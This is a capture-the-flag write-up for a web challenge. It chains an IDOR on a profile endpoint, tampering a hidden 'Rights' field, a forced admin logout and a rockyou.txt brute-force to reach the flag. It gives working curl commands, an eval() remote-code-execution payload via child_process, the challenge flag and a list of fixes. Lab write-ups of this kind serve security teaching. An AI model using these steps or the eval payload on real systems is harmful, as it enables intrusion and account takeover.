# Write-up — 07 · Multi-step intranet

**Category:** Web — IDOR / logic / brute-force (eval RCE as bonus)
**Flag:** `CLOG{S0_m4nY_St3pS_t0_PwN_Th3_1NtR4n3t}`

> Note: the folder is named `command-injection` because of the `/evalME`
> endpoint (see bonus), but the intended path to the flag is an IDOR → logic →
> brute-force chain. A full solver is provided in `solve.py`.

## Step 1 — IDOR on the internal directory

`/Internal__Directory?user=<id>` shows a classmate's profile from a numeric id,
with no access control. Enumerating ids, you hit profile `458` ("Secret Data")
whose secret contains:

```
Password (encrypted) For Intranet : oAeCisG7B6YSTb5pMN0M69UU5WqCSIL0
```

## Step 2 — Decrypt the secret (logic flaw)

`POST /DecryptSecret` returns the cleartext password if you give it the hash
**and** `Rights=1`. The form sends `Rights=0` by default, so just set it to `1`.

```bash
curl -X POST http://host/DecryptSecret \
     -d "Rights=1&EncryptedHash=oAeCisG7B6YSTb5pMN0M69UU5WqCSIL0"
# SuperSecurePassword!!))((
```

## Step 3 — Log in to the intranet

```bash
curl -X POST http://host/loginINTRA \
     -d "username=Secret&password=SuperSecurePassword!!))(("
```

## Step 4 — Force the admin to log out

`/login` (the admin auth page) is blocked while an admin is connected. Force the
logout through `/Deconnect`:

```bash
curl -X POST http://host/Deconnect -d "User=WebsiteAdmin"   # -> OK
```

## Step 5 — Brute-force the admin password

`/loginADMIN2` expects `WebsiteAdmin` / `<password>`. A brute-force with
`rockyou.txt` finds `sexymama`.

```bash
curl -X POST http://host/loginADMIN2 -d "username=WebsiteAdmin&password=sexymama"
```

The response returns the flag.

**Flag:** `CLOG{S0_m4nY_St3pS_t0_PwN_Th3_1NtR4n3t}`

## Bonus — eval RCE on `/evalME`

```js
result = eval(id + id2);
```

The `id` and `id2` parameters are concatenated and passed to `eval()`. The only
filters are: must not contain `app.js` and must not match an IP-address regex.
Both are easy to bypass:

```
/evalME?id=process.mainModule.require('child_process')&id2=.execSync('id').toString()
```

This yields arbitrary server-side code execution.

## Fixes

- Access control on `/Internal__Directory` (do not expose profiles by id).
- Do not trust hidden fields (`Rights`): privileges are decided server-side.
- Remove `/evalME`: `eval()` on user input is an RCE.
- Strong password policy + rate limiting on `/loginADMIN2`.
